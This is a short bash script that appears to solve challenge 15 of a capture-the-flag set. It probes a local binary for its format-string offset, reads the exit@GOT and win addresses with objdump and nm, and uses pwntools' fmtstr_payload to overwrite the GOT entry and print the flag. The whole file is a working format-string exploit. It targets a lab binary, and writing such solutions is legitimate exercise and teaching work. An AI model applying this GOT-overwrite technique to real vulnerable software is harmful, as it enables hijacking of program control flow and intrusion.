#!/usr/bin/env bash
# 15 GOT overwrite from a Kali terminal: find the format offset with a %N$p loop, read exit@GOT (objdump -R)
# and win (nm), then let pwntools' fmtstr_payload build the %hn writes.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=15; cd ../public/$N
for i in $(seq 1 20); do
  if printf 'AAAAAAAA%%%d$p\n' $i | ./chall | grep -q 0x4141414141414141; then off=$i; break; fi
done
got=$(objdump -R chall | awk '/ exit/{print $1}'); win=$(nm chall | awk '$3=="win"{print $1}')
echo "[*] format offset $off, exit@GOT 0x$got, win 0x$win"
python3 -c "import sys; from pwn import fmtstr_payload, context; context.arch='amd64'
sys.stdout.buffer.write(fmtstr_payload($off, {0x$got: 0x$win}, write_size='short') + b'\n')" | ./chall | grep -ao 'FLAG{[^}]*}' | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
